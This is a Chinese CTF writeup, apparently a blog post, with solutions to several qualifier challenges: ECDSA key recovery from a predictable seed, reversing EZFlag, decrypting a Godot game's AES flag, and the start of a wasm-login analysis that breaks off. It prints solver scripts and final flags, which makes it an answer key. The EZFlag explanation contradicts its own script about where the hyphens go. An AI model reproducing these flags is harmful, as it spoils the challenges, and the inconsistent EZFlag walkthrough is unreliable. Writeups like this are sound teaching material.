

# [2025年第十九届全国大学生信息安全竞赛(创新实践能力赛)暨第三届“长城杯”网数智安全大赛(防护赛)初赛Writeup](https://www.cnblogs.com/Havoc/articles/19422254 "发布于 2026-01-07 20:57")

![2025年第十九届全国大学生信息安全竞赛(创新实践能力赛)暨第三届“长城杯”网数智安全大赛(防护赛)初赛Writeup](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260107205731785-2073561292.png)
2025年第十九届全国大学生信息安全竞赛(创新实践能力赛)暨第三届“长城杯”网数智安全大赛(防护赛)初赛Writeup

# 密码学

## *ECDSA*

> ECDSA一定是安全的吗？提交格式：flag{私钥的MD5值}。

下载下附件发现有**public.pem**、**signatures.txt**、**task.py**三个文件

```
#public.pem
-----BEGIN PUBLIC KEY-----
MIGbMBAGByqGSM49AgEGBSuBBAAjA4GGAAQBCmmiMNZTXuR44GdzljZErCUcNgf5
jpCcPTL31HYx8EUdoFh4JC+4kUBFxTn7VzuHxFUBLYmNGO1Jow6QqpDfLb0B+2d4
vs4wjNqvFZ1ET79VDt1AcgySGWX8KlAgizrmIGwXJmp1UfewMhv2f5EDbu3vVU9m
f1WeP2aRaDHmG4ryVkg=
-----END PUBLIC KEY-----
```

```
#signatures.txt
6d6573736167652d00:01a76ff5e0a4490f314ab2a0650d4e9d6955fb154c39eeec2700fefac7b4aeef1230142b1466809d30bc61f32d9ce44757b604b09e211753032c28b64ef9327db44d00c9545bcb3def28828a7424c03d5b688b7ea0581372d9efc417724ab6624244dae9283789a7d7a2f8c2f820fc032dec0c3c2363f2b759e81248f75110344cd13c26
6d6573736167652d01:0048955974b1e4270bc53524e878c60e8664e2a71ae031deb7caba819024cf7ff64d2ec4036a902b1d801c84751c3f97d88f85f56b6451fb4fe7f6fcb8dec09d52d2010c44706874ea123630deb0ff48176cae1359a29161c5da30d47121f1f4432588b4235c78febcea2643a9522099d0a88025382af940a5b8b21c04143f01c8f54656
6d6573736167652d02:0098909b7f185210463f62cdc9f850ccf5e174317077a1473950072f1c3c0c085c851b4e0e8fa6c04eb4f978153da1286eac90f117cec35607f876a2a89e70d2dc6500547ef11dfd166bdf0ad9b11397017ad88c78e092e160867836dd371dd420bfd5e5cbde5fdee6716dd7e9dc2e0f8adc2d094ba055a871c926f5ed4bf54b7b227e05
6d6573736167652d03:0166fa469820ee3a3fff8848b1b923fa7c9b2c9be25c190bff9c0f717dd8785d5bb21e1504293c681ad9a176a708f033f2c48ae5b3b4331c4427a745d1f9bb91697e0094b1e2dde37573eee97da667319652981ca76e8cc0bed1a1be7d22bd350902636a4bad6ef3fb2d34520fb240aeb3cc1a8b156bed8f9bcd75186e18f626355386d1
6d6573736167652d04:017238d2b3fa48f6fdbf59c3ab2a68f5ad02cb5416d4a9413aef7f230394239bdc6834caef2f625c9be78fae3f810f792b62aac8a611dda1ef80091911ec138df6a101ce224300c0f51737f85609c072e88cb90317185f7b17530901903bc411d8f0c96972bb774a7354fffd4b59085a97785ad3f5e2b15a4239517abe5b6d5af7cc6e52
6d6573736167652d05:01d9dc3ab10fb415bbf126a1a30a6673715bb9d4a16c2e826cdb4cdd4196de80597f6c40dde6b0f15c02802fc58efa4dc35bc3b10f8837533dd7014ae7271c22f93701e6d6164d29aa1951badce9869896f7546ce63a46d151036d58ee03f2d67691efbc1278ceb1e56fc83bf180fc980cc39bed491b77a0081287fddd9d3dc5d7afd0d5
6d6573736167652d06:01fd7050adbd2abd1535e20cb3e8ec97e84aaad7bff77f89f236c68b57086a56c209952c12bc07339e24da3b65cfe14ce68d31d783539426658ea52618289bd5e0f601c06d685637ce97f43aa37735c63545173bde635958d3966570c93e549ce1a9990d366132310bf0632f958a317d133c4aacb2df3a413b481225e60b6b83f614a2e2
6d6573736167652d07:001d5a500f629d7c26be87fefd3f30bb439b1f845d17a8b1988b079e720eb7390dd20c12e4360618e33745840a7a660764a7bb7f15d321c217123d5b5c3affe7cb0b0016e21af949899dad91640ea2815cdb7b8cf4c951860a6d86a9997f88adc26f82ed56ffc9ad2aa0c0b11061fb4bcb4eda341a8f9a86e207a49f854ca67795689427
6d6573736167652d08:011fb2b74a3e33fed8acae85c5e1545530a11f028e16fba526d5caf33386c543eafa637de9103e5307b297a8c3b07cd238e99b640d2b6b0dc5f0d1d8abcfb6789d40000670fcce7a49c19b7171201aaa14a01073656d05c9f05a926a31ed8f73311609c8641857bc78c6646850abe6de77e060d558798c0a91c1bfeaaf7c69fac5e7ad6d
6d6573736167652d09:00981453fb596eba08fd7d8475f3d142cf5200a9b1d7d47609fb0230b9c12e265fd30e33ea4e86253486e93a6a3812921d199b2ef760e7a5d998083fe75103bf25290085e4417268e971b4e3d96fa741ab43e253ba5a4423587bf1c613e2027bb92bb9190052d39f80a1bb3005bd73929d3374160d9dbbcba08c3180a6bb56250ab0ce40
6d6573736167652d0a:011e3f7eae5ca1e9cad4c5be0f190edfb5c3677bedb0727b147c01b6598161ba771e1232943fc4600c7b6a0ca91896b2de5ab2ceb37b88a85348fe02800b0eafd86900401bb21d3eab830104e23f2a036a2d0e4579b38a85a1a349a4b8bbf7cffbe4a55e4ea7b03603be397acc7fc3dcf411513c21f3cb70f5d24e2293776363665d11f1
6d6573736167652d0b:00c91e871ee6f512e2b1a5f8efbc84f1e610a8c717f54ee00b27a191473c9dbaaafcbcd9beba65639e61ae07d0fca91aa1238a709f1f41852cc2772c5a958125a14101d9c23e2add2f193c298c4c10e08f475ec682aa4aa562eb96e914cd3d6feb6b79b394e017fcb5652e055d82fe971555f2a850ba4756f74aed882ef721b0274ba4b3
6d6573736167652d0c:00c47667dfd19da9313006cd787b129ac0dd9239a68f452c3c4dfd663b795e4c9e80ef55d637e7d9566e5048a8d71e4584b473e5d89ba56e4a08461638a9941cd11b005e215499c02d06cd76e1b2347e5cfefd8287fb7a77447c574dbe05a0c9db63399d69293ae872cfba6a2f9f3788c1441cb7bdbacd89aa12246736bc4f55e0faeb88
6d6573736167652d0d:014e4cc60372c1cf595b6b561ebb1cc7cb00bcfe63956835ae4c5bfd5357b8ea9b83f6e74098851e22c6fb6e64ba0b9798abf108671865102be609bdc1af5aad6e3000813cf2bdbd80258b0e3f01f8e1fc68e7a1f64c04a6688cff2aaf436942e89787ec2ef69038c17103ec8bc2a2826d805992956b701ca3216df626d9f2bb570f40a2
6d6573736167652d0e:01eba6e7a3c334eaab8cc4706f5482ef3ad16177f87050b417980e80542e76fe49909a57f2d2df6e548b0527f31e0572b61324d402e722c1d7c7a80dd88a6d232dc301f457d14bd5600635c48798255e425a41125fcd1c55abbd3d8683ec03862d8a77bf7598ce48b08baa09b4326481d0df8f0e0ccc3df2cbfe43eb6449c90cb11e0754
6d6573736167652d0f:0024dba7599eb057c86945929ccc3c608328459035a670d82de680bbda8e7444dd56085cbaf3e8b8a4841d8b2f3ce342b92aa6477154b52cbd8f704d44cf325a739900cebb63762b24338d1a72e1860c62879d773e7b7b7f9bb0270f7cd3bf5a20d9e7c26eb9264600a11fcf098c73bf019befda3e62025c105d1c58c1a66f1da4b394b4
6d6573736167652d10:00e2804bf62999c046424f090a7f89cad8990ae17dcb3602df6ce0106c5e66b3bb7d21571df6dfde6d134bc32d7e1dd67f05b8b6d782c751e1e6e2fd8fb1cbd88f5c01ba8b00fe5579835654c6f6b07e4bc493097075376bd6d6335605f7193a2373b6f5af9b145805560498814f2b98f3936bb191dee2c22cc16b82897e32340a24c159
6d6573736167652d11:01237da7a9445906c198b652b97472c4ea90cbca81fed5d88d2322e8102e3ec31ea2a3e88e790ca709a69c7b685cb5d55b9f3c7f7105689040a7907bdf7566c18ef701690d48628987e045fe86b43cc3cd7f71d6661eaad1a1d05f1c83eb1e107b42c53784c93a67a44bbde91f0649e24f84c8a72734c65d7d58ea3bfd6115eeebf07037
6d6573736167652d12:01ffa3421db751cadd2f0758b41a82f9ca40624324c9b9a3403cb08b42aa83f195bb7453467c709d94702ad736a0956e2203e63cf9d5ae62fdf84e3469e4762a4a9200e379afda8228ba8f00b70aeb391148ffeb9a4d304b040add776cd15c49196fe2c865ed960fca3823582abfa2c2c6919cd7a4dc0ca359f43dcacdfb5855c4c80975
6d6573736167652d13:00ccee46ac55897b1e168fd0b1a5d5ea098dc5b149a5385a68c8c8550c2394a49b732c509ccbd3573f9a92b31cfb0c35683e014e482d3a88bc1106f56a39b6d6251e01b04191307a9ada16664c72a3cc48e6faf7322236cb01e5572564b59cec2344ecda846f6d8404ed3790c0c4cf0e1390f4f7cbd175451cc55fd54aba0c76c202ca08
6d6573736167652d14:0097ebbfb75cf0d182e88659ac855844a5e1d08418f170a7b1e96921bc4d6b51f2c6a27c4b7058fb494eb2b0918eeeb5f5aae50d12d864bdf1212882aa1d62f45449004638bebd5e1322a21b4013139e1e86008fba6fe6cc65d4580ec77cc5122ddd624d39d116600084de81d2b745440728334a4efb5f24b5747432cf0aa69b252a14e8
6d6573736167652d15:01fca9fd4c4e31bc403a18b374c55e83eeb151be10ddeb1a8b3f37f330ab9117feba073a95d2bf128087a1a21593f60501b9863f00b6b0407df0f8019912d8b0113f0007dbdbca675580534844443bf6e996783e7028c1e9f5da8ff894dee1f151299726d0f04856888708aae28474e1f8b5c06c8436589b2882fc73d642aed613a1d9f4
6d6573736167652d16:01ec046a141d37004729460d2c47c71839112d0d1b405bc9fb8497c8ce5cc0d9664ae251e206cfe8ccd5fb2677f606aaf3f2cc164bc3f6c5086692251619ad19d13d00b7de97e501cd53108141f0d68b4e493e02595a489d53ddadb2be35198f5bc9b3a7c1793b67819348aacbd3df6805ebb6581af9a936f5ceb62c63724a626924cc2e
6d6573736167652d17:006f61f271a0bf0198d39bce0a6f31d1467e2b2c2aeb40ca90921de07882f297a30f23136e632741e6d43b39244415a0f2da53d2085e150067da4dfc930dfa8ab5f20133c9c3e4f0450e78c697b0c3ed6b596a785fb0e947c5b72789eae529757c35ad313b67c26e70a945c7b6a45b4107d3e1d787b5ca90e3e1b8f4e27e19fd553361a6
6d6573736167652d18:00d1a7a824e3bdc8d53056e1ed4d98279cbbba1cfdc3d7a20cd6915c539c34011e31d5f037be796ba97e0efd3cbe184e0c82c8bafa0e707140a167aed8f99a0d1b78003bf65e481fbf0f52b4e14228f4fe8cdd8616f0fd12ae3523f4eb8c5ce7f50b4d9d0f9e40278f349e7eeb021e0fd5973435393892944db5208736f20751db03dc4b
6d6573736167652d19:015495a576fcfd99c72f079e2a78a908233baac8af2f831cbb1eea036ea02f7c2db436465b80d7ed4528f7fc0cb982a28e3ac6c88db5a89f2284536475b84455b9dd0094e5775277663a5d58733d77f19b3fcc335751788cc5d621ea0b977652edbdfb96c5855137e351172165a11561eaa92fd3250060ce2b58d48426a93aef23725440
6d6573736167652d1a:01da9177c23f8eac40c489da25bba65a9595f0f0ae83cfdd545e0cbd566d697bcb6a6fe4fe174fa35357f08eff211b7931e5892558c68aa61d874504bebcde5ca1950182f7d1830748eb79e84639f3acc33dad16925afb928ead3d4ef5ad43780758db5626b4807b7c81d21ae7144bafbfc17ec751c3dd97d2595f71b024d41e826482d5
6d6573736167652d1b:00ea878d4736045e560c831344e796ef915e232048c286a9e8e64c7dab77f2c71a251c72347ad2e432dfd5433f80a0b1c865d3b5d58e194fe6cadb2d963635a98492011eb68a927c3281ed586eea4c1f4817fc35b92dad5a1d322fe22691b2df83578dfb40ba127ba8f6b42db886e20fd215c1eb9f3e0fcb575056f7c7704876d9a8c839
6d6573736167652d1c:009ed0b7cb58cb0a4d88d307960c2fe4ecbff4a5aabccb2adb42fde666701f2a2b09481bcb3cda6ce02a0fe3ac2abd84c8e251e0e2803e3274d17807b7a0e54d42dc01681e835a885ef04424cfa8ab93e3d42862a0987665e5db6ac8236215b7bca30334a2db02e43a3b402ef1781ed3716f7048511a048d11bf20292eb31fc7c9b3d9a8
6d6573736167652d1d:01492500c7cd7b0217f6558968011a60ef36738cb11eed25aa85e95e1f930c300dacbb0e1dd1782889c85ecfe3748b4fa97fc3a4b93203b099365ff333b89599823600aa90957aff08b37d52c4a014e8b8a809bc89b8e03dee71b330856adbb469c403449bd2cc654aa7d96ed80dcbb410e913969d42c15e4665b6010978f4b36a99fc50
6d6573736167652d1e:0177da0903cd127758583ed66dc44eb737c50868cc5ac48ba86a800c3a466f4e5958b6c107918754133fbc18ce3a2e6a98e98e246790a52f220949fd6aa577864f8b003b1e1803d0b18144c03df5f0b85424ae3944844d5d9c7f95f87e64fb0b9ee41a2716c2765a724b74d52fba79933e0fc2eaf3260ce95116afe92d47175867a9b66d
6d6573736167652d1f:0056f3c0e1a7739fb937a449f8f3d709c980802e41e1476ab1e0307aa65ef6b482d535d8fca7975b2403bf670c5ac21750ab056880fc8af778e22539b2fc384a5b7501dc71b15e388ff7388f38efb82f3bdd13271f194779b86c1634fd3f0adb1f5b7967e6ff26e6a143b09da438a09811765bffdaa80d48ed1d78868be5c0aec255cf50
6d6573736167652d20:003362704d917b5320acd6ce619a9f8c90aab23c8b9d51ce12fb555277f23854bda2d94b099394753286c9dc72e86dd071943a36140837f6b88e4511513f8cd3789800d08ac9f24090c808651fb5d51f1f944d0c5b8811b019c45d9cf159f51d4dc4a9d890dbf763d749e3b90223cf5aa4d7cff86147079522f7229f41c51103b0ffac96
6d6573736167652d21:0139993757c81db79fe540ae9868e49bdf94c947158e5f62e1d1081d6a0d5c73206e5545de339b2106f951e9cfefa6ab5dfada5f0ec1738b67ab55631330b7126ced00fe6a0a5b8f16afc4b0dd1432fdd92f86bb54437ece4897555da1f477f408830f7b7c0cc07c0ece8cb673c02407ccd4a113eb95339acd8029c0c39fdd9160160eed
6d6573736167652d22:01178fbb501848bce60be55e05ae06bd96e05911033bd511d76f0a0e95dc8c9eba4aae85f6bdb7e4330136603794af6270491ad63156e7bc7a00ec14d96ed6227b550196049003ca19d8b6e48d8861c62defabc7e5c0762dcae2947d0bb872fffa38a73cbdf93c82d89c94c30845002706462772acba04b552782402df0a5a96700b6128
6d6573736167652d23:016c072aa6d41b06496a320eb37465514abcc17d8911d85bff51d7d66bc55d57512327fb3c5b35b177cdde59efa254c418e5e4a070a0b2cfb9c9aa6216355007ba7101402412a90406c68b72e4f9eacc3acf7fda2145fc36848d8963a80ce4546a1c028e1d1be3e1be30f937d574601e95bdec6faf1c3f7695434ca4551b4ae1b03c5d7a
6d6573736167652d24:011d5aa22a30c68f5762faf481fda92b5055e46c8c2fc849eb607b862ff63e1a76d80ee0d6781130a46a9486e6e945a41652beec6de720c6b1d43e0a659eec6312e9017e54c82d6409be8dc3271b3032e25bbdf66a2b7016a5b7b75ebf21f68df92fb63ed62417fbb4ca51fb9dc0d15a5ee25e86feb2cfd6c1b25824a33b526391cf165c
6d6573736167652d25:00dcdc8736eae1cd52ca60f285ec53f9941e12dae1f1307b556258e05a52ced95b4d424bce6a5d0f26583a86445e8acb55584d9f18a0163ac917689c8b8b90d4fac00025fba28a8c5a6c92413558dd69025b14106db90a7d134336472e686b5ba80b9dd871e7977d48c60a4bda79d53787d8110572bf03a92b90b5f3d3e26f387151f5f9
6d6573736167652d26:00c138949c2338f0124f5c07bc134890378c45b7c01126bba05c19282c6db6bcf8267383c04483fac58d9f3f0496ca53861f483fd7bcc6c66583416da3c5ad8cb37500cd917d4dcd20dbf0a33b228434114028f1cb3ad49fe88dc0cb749879d5e7805592811bc0d84ed02feac51f7ed6ac877f8bf0481f1a70c87fed4f1099a0314272b3
6d6573736167652d27:00b61ba748b93ae3900bde6639653afda72412acbf43dc8a0b009d4a7e6f3d79a7c766eb147ca1d4d650485c97a4e39de3294ab4e71351dc1e3b227a0b96176b2e2800e68e49bc94f8089d553c491eaf2bc469a37d87c1bd02b25b7779609e39dfe81327a2da8dddddd1edd25f6417e07caf223a0d8d7dbd0a85e429719e74c3708c2115
6d6573736167652d28:01c36b99c52e1d04a718cea1726d718fe592764855812affe6cb26b8486dc7a57af9dcb935b22303ab600c05d5bccd7c025d91d35f766cb95fd55d68c5a79b59fc2d00017a9d559659e9e4fca723e6db89c6a473e7a2ba3e075b09c4bde0b8c6a00b12867592658b40ac92759dff1f2c427fc22f96068d2c7a60947e323cf78408f58c45
6d6573736167652d29:01556d0c7cc5521828c6c3cb66fe3fc87982c0bee8e92c1719e4fb03ef0de8bd517d563ad28252ca3254e81923642ecb69a1f2e231f95e6b4683b241fbe75e01173501d8f78b201e4d303eaac4fc332b925ba181327af7def2ce4fb51097b9df1aff1c7b62b3f7f9cfe23464855aa3817cbc3c13099cf5964d8d61272480221a0e75ce2d
6d6573736167652d2a:00545f4874bf83fa234bd95b8152fbfc1e2413df63e1a974cd7510c9cd1cbe69364f4c4746ab00bca71b480436ffe8e5f374b8efc76e655b5e71e9b4a7a126609b2f01e46bdbb6fd72219f23dbc29c0e02ef4780f0bd5b98b6c7017705f682d6647edf46f4f73a2a63802b23ed8723571d02f98460406ebfc283b694ed3eb784ff4b9ab6
6d6573736167652d2b:0172140529c3e8753bced31f1af91b0b86a5fbcee479614103a8af9cd581b570b5ac0ba58b09bf2349429a25e59c9432b71e18e02b9dac762daa58a41d8db74ab5ad017d71d0a0f3ca01a9a9276b233a5b2584e412f0d8f06c450a647d102fb81107c70d67bc36dc8e0e91eaa4aca5e50dea4550bad18c004af53dff98a64a9c39f1cb89
6d6573736167652d2c:011ca9b82802375855987c151c9d99b64a9cd4a838d5e0196fecd9c57a47399724f2d3227a2fe47c6cf82290e219d6772452ea4d4d9703513a9eb1620447e76e1dc5001fc1023877ac0d26e1807de4f83afe99e3a38fc7f89d2e18190c326fdba4ef236f7c24695950c1db36be3ce53247f13d4d151e25062a05d302f942decbea24df96
6d6573736167652d2d:011a4482948327252cf3288a3690768dc8109bbe813b366b22becaeb78405f4a52e1ac8e35b79a065988f555de010fbc06af63da6095616337164292e0a54482a4ca01a2eb630a5a100d27376bbcb6d704eb15c561ad14118e69a2565d64039f1998d43ed84dae7532d6876932dc729658c05191ee820766526dc8beb387e68815be72e0
6d6573736167652d2e:01eb6647e1e937221e3f41e3581c31d420c1935a114158acd6d8c730a9ab76ad30202632d9f7f1e8e63f36268d21aa581f9f723a28e454f7ae72192f38f0b77b53b501a13889378ccdf78fc7700174dfb8a0d69d8d302d0f50d97af8b20d639bcf5a1631bcb5ca47d285605f9f0eec58938d10cd23bb7cbbb6b34fb95aed36c672b753ca
6d6573736167652d2f:00e0c12420c9873cf507dcb6719209f0ebdbcc8b3e182299dac8712a892661ed27ae2cf34769de65d48ed85355fdfd0a5e32513dd70f1b041ef38d519a9c6fe61d9d0039a45fc01672d66ca55084ba0079d9c4426bc790a237d15d956f79b1ed8ddab24752cb2799dfe158ffb87cc037b357980c4d063c3f88f10883d8e526538900f8bf
6d6573736167652d30:018425b6b4937e6fa1378a7dd7066322f19e108f3beb1b9b9845f4c038884a548be3080a312c0ee3f8d897ed8c7ef90d22de3cc37fc0512cf32a751229648b87ac9a01b65e9827942969986ecd2e9f8f412c8629643935a2587991773ec68017ecec4b31d8f03154c61fa3c40824f9c4222354828f526c728198af42b63a8be73bf2290f
6d6573736167652d31:0198d9bce50038f38774e0d3808d423c53f004765643d2665a79b7d64d97ae514108e269738009dcf1984e74ec69e4543bd5147cd9d65ca23bd8030a0d795c6a852700b22d82f8265150aad97868bc24cb4e26bfcda300cae357772dd80f0f6a9cfc8ab65f55d9ae814f07724ff2d8f43425c0e6cac955bed11e6718f715ff7a2dba1efb
6d6573736167652d32:010a1dce51dc855e06d4320dba8e7b3b87996561013cfbb9573d27783b475b9f591a1c6927e1ddfb78e9c7d4492b1bcb32cdaae5e65b179442a8c68382e42235402300f4070a856fac3bfd515ed961d4e751d1f95648165fe8afaf33874336abc78292b229e67930922e407baf596ba6499aceffdada6839344a32f5a053df6fb3784be5
6d6573736167652d33:0143e33bb42a105dbe232b362b52f512d9fd4ed7dfdf912acf3695f1a9069d4ed7fcb38e0436a7cfd94845635c0ff3c6e414114c5e023f0844076baf8d303e2f3136018378d9b8f7293ffe320bb6eed3c940eb9085b73f4cfc60c38d80978a7c067b6793fdd383ef068876684f727e6def68b7eae9d29f696b305f1bd2de064355f31b71
6d6573736167652d34:01c5dd98454498022e86fc5473d2411d0c76320e76475e1a21dddf1c007875d417f332eb93e312a9ff5a76e913ac04917460ccaf263b0c6d2a99be044165a640da5d016564a6c4b7e0558690ee4eccad46f99715aca2498ccf7c5080e256735f0aa7582321b4bb36e61ba3723432ebd251cc735bab884d29fb8077f2f95177af52704883
6d6573736167652d35:01abf27be3f320735f021fdb9ae7dba731c4aef333f6b3e96c6c92d3043384181e1bb3af6e9c5f7933c4db068e66bbcd208d9caa7dde0d33ae8d9dfb251806bf66a501400791d74ae8bf432a40d275932d9f63f1fd19bea0ffbafddcf5c2377f34b55c0a881ca1bc31272856253a5144ad847a4edf31e3fca8e3a3ef53b5cc3ca9244f89
6d6573736167652d36:01baea8c9e1d46f1cb0290f3af063871e35f93e3d52a3381ba94ebfd846daf9b24cb10b596cfc95e3688a9309c58b1d30a53ba48f9f557a091c689f4c8a7dc70aea30094a95340279b0c4f9d11cebdb54ea73ea2089928d8e2b04ba72bf185ed5b57f5dad28ace68265b2f5866ec1ee7e4b469a7ad036249befbb89d6375f2b049945eae
6d6573736167652d37:0171ccc639b6cc446c24bd6dfc4da06679feceb9cec519f9fb9d819e43bfcfd949aff68b7403ce0ea33e313d320b2a3c95ee4c4adeef44e613724ce87290a8d86ed8016e18f2946a9269e6e3a5ffb4dd5b8fc9e5dfdcc3fdb6d1910441860256b91ae9845374c0508d5ef2f309d1917e28304a9808d73c5d77fedc419bfdec09bf1c2a60
6d6573736167652d38:0062c81df5a8c32671062ba97f67e78edf885c8fa9aad165cedfc84530b329d8dba67e0debc9fc39e52d809ccf4279a191054e487e48820ddbb65f2a56bdb338dcef00764dc58d38f892bc723ad686e5e5c852b26dc42d62eec809953b318f849e26368653458c927e890dad004fcbbd17c1a8476578b316ca187de2e3a07496b5612714
6d6573736167652d39:019446ee444a7ba1dd815e4d20e03a546ee74a5ae5b65b04b2966bc2356fed569682c278bdcb565129952203c24c20f17bcb0b6928c57a4ce5788642f0dcef69d2a601d305c76210ba90cfe5ef33d20b917d63874e7c398e0960ef361d1a9892a7cce61436aa4002b44ca964cc52ca879f07f7b2960e4f42c8feb26467b518293ce05d6a
6d6573736167652d3a:005156879f5367a9f62300fc802dfd7e38852a00fda7f79188c9d062f8bb9b707960fcf91445a2d489d8b18b8ed232871c7d7378836017dc7cd6797ad09f372284600125a61a5480533c6a4567226f03e0ab98175aea2b9ec6e6ea714196f779e0908d00c8e8de98d442e457e61f3b879579d2bf773db8e4f9a53aa851ecf8e46c4448da
6d6573736167652d3b:005c580255e896b3a34b3d1a262046e760dc1bc297ee3a810a7ed3e56b2cb74dbaa491d715cd2a72f4a9c51868272d57d9b2b30af9d99d0c54f44f6a5a53ae64b02401ce5d1106db8a3be0e7ec3ff3dae717d1041189e496b8b39ccb443290bb097c1b6b1201f762d420eb7fa9d17e16deb1cf27530a7fd1fc2cd1fd805a5f3684580c41
```

```
#task.py
#!/usr/bin/env python3
from ecdsa import SigningKey, NIST521p
from hashlib import sha512
from Crypto.Util.number import long_to_bytes
import random
import binascii
import sys

digest_int = int.from_bytes(sha512(b"Welcome to this challenge!").digest(), "big")
curve_order = NIST521p.order
priv_int = digest_int % curve_order
priv_bytes = long_to_bytes(priv_int, 66)
sk = SigningKey.from_string(priv_bytes, curve=NIST521p)
vk = sk.verifying_key

f_pub = open("public.pem", "wb")
f_pub.write(vk.to_pem())
f_pub.close()

def nonce(i):
    seed = sha512(b"bias" + bytes([i])).digest()
    k = int.from_bytes(seed, "big")
    return k

msgs = [b"message-" + bytes([i]) for i in range(60)]
sigs = []

for i, msg in enumerate(msgs):
    k = nonce(i)
    sig = sk.sign(msg, k=k)
    sigs.append((binascii.hexlify(msg).decode(), binascii.hexlify(sig).decode()))

f_sig = open("signatures.txt", "w")
for m, s in sigs:
    f_sig.write("%s:%s\n" % (m, s))
f_sig.close()
```

| 文件 | 作用 |
| --- | --- |
| public.pem | 公钥文件 |
| signatures.txt | 签名列表 |
| task.py | 生成公钥和签名 |

**逻辑分析：**

| 步骤 | 代码 | 说明 |
| --- | --- | --- |
| 1. 字符串哈希 | sha512(b"Welcome to this challenge!") | 用 SHA512 哈希字符串 |
| 2. 哈希转整数 | int.from\_bytes(..., "big") | 将 64 字节哈希转为大整数 |
| 3. 取模曲线阶 | digest\_int % curve\_order | 确保私钥在曲线范围内 |
| 4. 编码为字节串 | long\_to\_bytes(priv\_int, 66) | 转换为 66 字节（高位补零) |

其实题目给的**signatures.txt**和**public.pem**都不重要，只需**task.py**即可获得私钥

```
from ecdsa import NIST521p
from hashlib import sha512, md5

challenge = b"Welcome to this challenge!"
# 1. 计算SHA512
hash_val = sha512(challenge).digest()
# 2. 转为整数
digest_int = int.from_bytes(hash_val, "big")
# 3. 取模曲线阶
priv_int = digest_int % NIST521p.order
# 4. 计算MD5
flag = md5(str(priv_int).encode()).hexdigest()
print(f"flag{{{flag}}}")

#flag{581bdf717b780c3cd8282e5a4d50f3a0}
```

## *EZFlag*

> 这是一个简单的逆向，轻轻松松获取flag

将附件拖进`IDA`看一下
找到`main`函数,分析一下逻辑
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260104195721179-1821363799.png)
**逻辑分析：**

| 组件 | 作用 |
| --- | --- |
| 密码验证 | 严格匹配 "V3ryStr0ngp@ssw0rd"，否则退出。 |
| 正确后逻辑 | 生成 32 个数字字符（0-9），每8个字符插入`-` |
| v11 作用 | 递推变量，通过公式`v11 = v11*8 + i + 64`更新，作为 f() 的输入。 |
| f(v11) | 未实现，但必须返回 0-9 的整数值（确保输出单数字字符）。 |
| 输出内容 | 整数的十进制字符串表示（如 f(v11)=5 → 输出 "5"，不是字符 '5'）。 |

据此我们还需要知道`f()`函数的逻辑
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260104195803831-1714737326.png)
**逻辑分析：**

| 组件 | 说明 |
| --- | --- |
| 斐波那契模 16 | 计算 F\_{i\_1} mod 16（F0=0, F1=1, F2=1, F3=2, ...），结果在 0-15 范围内。 |
| K 字符串 | xxxxxxxxxxxxxxxx（16 个字符，索引 0-15 对应字符 '0'-'F'）。 |
| 返回值 | 字符的 ASCII 码（例如 K[0] = '0' → 返回 48，K[1] = '1' → 返回 49）。 |
| 输出行为 | 由于返回的是 ASCII 码值，main 函数会将其作为整数输出（如 48 → 输出字符串 "48"）。 |

分析到这里，我们还需要找到`K`的字符串，通过`Shift+F12`发现可以字符串`012ab9c3478d56ef`
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260104200737930-894081248.png)
发现这就是`K`值
编写解密脚本

```
K = "012ab9c3478d56ef"

# 预计算斐波那契模16的24项周期序列
fib_mod16 = []
a, b = 0, 1
for _ in range(24):
    fib_mod16.append(a)
    a, b = b, (a + b) % 16  #模16确保数值在0-15范围内

v11 = 1
flag_chars = []

for i in range(32):
    #使用当前v11计算索引
    idx = v11 % 24

    #获取斐波那契模16的值（用于K字符串索引）
    fib_val = fib_mod16[idx]

    #从K字符串获取字符
    char = K[fib_val]
    flag_chars.append(char)

    # 在指定位置插入分隔符（i=7,12,17,22对应第8/13/18/23个字符）
    if i in [7, 12, 17, 22]:
        flag_chars.append('-')

    # 更新v11（v11 = v11 * 8 + i + 64）
    v11 = (v11 * 8) + i + 64

    # 模拟C++ 64位无符号整数溢出
    # 0xFFFFFFFFFFFFFFFF = 64个1，相当于64位掩码
    v11 = v11 & 0xFFFFFFFFFFFFFFFF

print("flag{" + "".join(flag_chars) + "}")

#flag{10632674-1d219-09f29-14769-f60219a24}
```

# 逆向工程

## *baby-game*

> 请找出隐藏的Flag。请注意只有收集了所有的金币，才能验证flag。

由图标发现是个`godot`小游戏,用`gdre_tools`解包一下
定位到`flag.gdc`文件
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260105193122831-2074060418.png)
又在`game_manager.gdc`找到关键逻辑
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260105195635456-706026705.png)
就是将原始密钥中的`A`替换成`B`
密钥从原始密钥`FanAglFanAglOoO!` → 修改后`FanBglFanBglOoO!`
再对`d458af702a680ae4d089ce32fc39945d`进行一下`AES`解密即可

```
from Crypto.Cipher import AES

key = b"FanBglFanBglOoO!"
cipher_bytes = bytes.fromhex("d458af702a680ae4d089ce32fc39945d")
plain_text = AES.new(key,AES.MODE_ECB).decrypt(cipher_bytes).decode("utf-8")

print(f"flag{{{plain_text}}}")

#flag{wOW~youAregrEaT!}
```

也可以用**赛博厨子**进行`AES`解密
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260105201731858-1074531911.png)

## *wasm-login*

> 某人本想在2025年12月第三个周末爆肝一个web安全登录demo，结果不仅搞到周一凌晨，他自己还忘了成功登录时的时间戳了，你能帮他找回来吗？
> 提交格式为flag{时间戳正确时的check值}。是一个大括号内为一个32位长的小写十六进制字符串。

**文件分析：**

| 文件 | 作用 |
| --- | --- |
| **index.html** | 它加载了release.js模块，并在表单提交时调用`authenticate(username, password)`函数。 |
| **release.js** | WebAssembly的胶水代码。它向WASM模块注入了`Date.now()`函数，这意味着认证逻辑内部依赖系统当前时间。 |
| **release.wasm.map** | 源码映射文件。通过分析该文件，发现WASM内部使用了`assembly/sha256.ts`和`assembly/base64.ts`，说明`authenticate`函数返回的可能是经过哈希和Base64编码后的JSON字符串。 |

**校验流程：**
根据**index.html**中的`simulateServerRequest`函数：

1. 用户输入用户名和密码（测试账号为`admin`/`admin`）。
2. 调用`authenticate`，WASM 内部获取当前毫秒级时间戳。
3. 返回一个字符串`authData`。
4. 执行`CryptoJS.MD5(JSON.stringify(authData)).toString()`。
5. 如果MD5值以`ccaf33e3512e31f3`开头，则认为登录成功。

**时间范围：**
